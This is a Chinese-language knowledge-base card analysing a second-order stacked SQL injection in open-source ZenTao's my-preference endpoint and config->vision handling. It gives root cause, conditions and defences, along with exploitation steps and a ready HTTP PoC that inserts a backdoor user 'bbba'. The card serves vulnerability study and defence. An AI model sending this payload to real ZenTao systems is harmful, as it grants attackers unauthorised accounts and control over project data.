---
id: web-generic-sqli-zentao-preference-config-second-order-stacked-insert
title: 禅道开源版 my-preference 配置项二次 SQL 注入：zt_config 的 value 覆盖 config->vision，router::setControlFile 直接拼接导致堆叠插入用户
type: scenario
domain: web
path: web/generic/sqli
technique: zentao-config-second-order-stacked-sqli
tags:
- zentao
- php
- second-order
- sqli
- stacked-query
- config
- insert-user
affected_versions: 20.0.beta1<=version<20.2; 18.0.beta1<=version<=18.13.stable; 17.0.beta1<=version<=17.8
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1091
  verified_at: '2026-12-12T22:16:46+08:00'
  notes: 已对照原文与6张图核对：my/control.php preference 无校验落 zt_config、parseItemPath/data/quote 转义流程、commonModel::loadConfigFromDB 经 getSysAndPersonalConfig+mergeConfig 覆盖 config、router::setControlFile 直接拼接 config->vision 进 zt_workflowaction（开源版 edition=open、module 需存在、方法名不能 browselabel）、PoC 堆叠插入 zt_user 的 bbba 账号与图06一致。affected_versions 已按原文三段区间核对无误（20.0.beta1<=version<20.2；18.0.beta1<=version<=18.13.stable；17.0.beta1<=version<=17.8），未改动；修正 PoC 中空格为原文的 %20 编码及 browselabel 细节。未运行 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-zentao-preference-config-second-order-stacked-insert/
draft: false
kb_aliases:
- 禅道二次 SQL 注入
- ZenTao second-order SQLi
- my-preference 注入
- zt_config 配置二次注入
- config->vision 拼接注入
- 禅道堆叠注入加用户
---

## 一句话结论

禅道（开源版，受影响区间见 frontmatter）的 `my-preference` 接口把任意 POST 键值原样写入 `zt_config`（写入时只对 value 做 SQL 转义，数据本身保留引号）；随后任意请求在路由初始化阶段经 `commonModel::loadConfigFromDB` 把该配置合并进全局 `$config`，`router::setControlFile()` 又把 `$this->config->vision` 直接拼进对 `zt_workflowaction` 的 SQL，攻击者存进去的 `1';insert into zt_user(...)#` 在第二次查询中闭合引号并堆叠插入新账号，完成二次注入加管理员。

## 原理

- **第一步：任意键值落库**。`app/zentao/module/my/control.php` 的 `preference()` 对 `$_POST` 不做任何校验：`foreach($_POST as $key => $value) $this->setting->setItem("{$this->app->user->account}.common.$key", $value);`。`setting/model.php` 的 `setItem` 经 `parseItemPath` 把 `account.common.<key>` 拆成 owner=当前账号、module=common、key=<key>，然后 `dao->replace(TABLE_CONFIG)->data($item)` 写入 `zt_config`。
- **写入时的转义只保护第一条 SQL**：`data()` 对每个字段值调用 `quote()`（`dbh->quote` 转义单引号）后再拼进 `replace` 语句。转义只保证这条 INSERT 本身不被注入，数据库里存下来的 `value` 仍是原始字符串——包括引号、分号和注释符。这是二次注入的典型前提：**数据在存入时被转义，在取出后被当作 SQL 片段再次拼接**。
- **第二步：配置被读回并覆盖全局**。禅道路由初始化会调用 `commonModel::loadConfigFromDB()`：`getSysAndPersonalConfig($account)` 从 `zt_config` 取 `owner in ('system', <account>)` 的记录，再 `mergeConfig()` 把每条记录以 `$config2Merge->{$item->key} = $item->value` 合入 `$this->config`。于是攻击者存入的 `vision` 配置把 `$this->config->vision` 覆盖成 `1';insert into zt_user(...)#`。
- **第三步：二次拼接点**。`router::setControlFile()` 存在把 `$this->config->vision` 直接拼接到 `zt_workflowaction` 查询中的分支（非参数化）。因为 `loadConfigFromDB` 在路由访问时执行，后续任意一次请求都会带着被污染的值进入这条 SQL，`'` 闭合字符串后 `;insert ...` 作为堆叠语句执行，`#` 注释掉剩余部分。
- **进入分支的条件**：该分支与开源版的 `$this->config->edition` 取值相关（开源版 `config/config.php` 默认 `edition=open`，旗舰/商业版无此问题；原文 PoC 同时提交了 `edition` 配置项），且 `$this->moduleName` 需要能在 `zt_workflowaction` 中匹配到任意一个存在的 module，方法名可任意（但不能是 `browselabel`）。
- **危害**：堆叠 INSERT 直接向 `zt_user` 写入任意账号（原文写入 `bbba`，口令 MD5 为 `123456` 的 `e10adc3949ba59abbe56e057f20f883e`），随后可登录后台；结合禅道后台能力可进一步扩大权限。

## 触发条件

- 禅道版本落在受影响区间：`20.0.beta1<=version<20.2`、`18.0.beta1<=version<=18.13.stable`、`17.0.beta1<=version<=17.8`。
- 目标为开源版（`$config->edition` 默认 open 相关分支存在；旗舰/商业版不存在该问题）。
- 攻击者拥有任意一个可登录账号（`my-preference` 是登录用户个人设置页），无需管理员权限。
- 数据库账号具备对应堆叠语句执行能力（无只读/禁用多语句限制）；`zt_workflowaction` 中存在可用于进入分支的 module。

## 利用步骤

1. 登录任意账号，访问个人设置接口 `POST /zentao/my-preference.html`，表单携带 `edition=1&vision=1';insert%20into%20zt_user(type,account,password,realname,pinyin)%20value('inside','bbba','e10adc3949ba59abbe56e057f20f883e','bbba','bbba');#/../../open/rnd`（注入载荷放在 `vision` 值中）。
2. 该请求把含注入载荷的配置写入 `zt_config`（owner=当前账号、module=common、key=vision）。
3. 访问任意一个能进入 `router::setControlFile()` 拼接分支的路由（原文用 `GET /zentao/project-method.html`）触发二次查询。
4. 到数据库确认 `zt_user` 新增记录，或直接用 `bbba` / `123456` 登录后台。

## PoC

```http
POST /zentao/my-preference.html HTTP/1.1
Host: target
Cookie: <任意登录账号会话>
Content-Type: application/x-www-form-urlencoded

edition=1&vision=1';insert%20into%20zt_user(type,account,password,realname,pinyin)%20value('inside','bbba','e10adc3949ba59abbe56e057f20f883e','bbba','bbba');#/../../open/rnd
```

```http
GET /zentao/project-method.html HTTP/1.1
Host: target
Cookie: <同一会话>
```

## 变体与关联

- 变体：`my-preference` 允许写入任意 key，其它被 `loadConfigFromDB` 合入、且日后进入非参数化 SQL/字符串拼接的配置键同样可能成为二次注入出口；排查思路是“`select ... from zt_config` 的读取点”与“把 `$config->*` 拼进 SQL 的写入点”两端对接。
- 关联：禅道其它注入入口（路由 account 参数、搜索 words、block orderBy 等）均为一次注入，与本卡的“配置存储→配置合并→SQL 拼接”二次路径不同。
- 边界：写入时 `quote()` 会转义引号，直接观察第一段 SQL 日志看不到注入；必须确认目标版本、开源版分支与堆叠语句能力。

## 检测与防御

- 修复：所有 SQL 使用参数化/绑定变量，禁止把 `$config->*` 等运行时数据拼接进查询；对 `setItem` 的 key 建立白名单（仅允许已知偏好项），value 做类型/长度校验。
- 加固：`zt_config` 读取合并后禁止进入 SQL 标识符/表达式位置；数据库账号禁用多语句执行；对写配置接口做审计日志。
- 检测：`my-preference` 提交的 value 含 `'`、`;`、`#`、`insert into` 等片段；`zt_config.value` 出现引号/注释符/堆叠语句；`zt_user` 出现计划外账号或异常口令哈希；路由访问后数据库日志出现第二条非预期 DML。
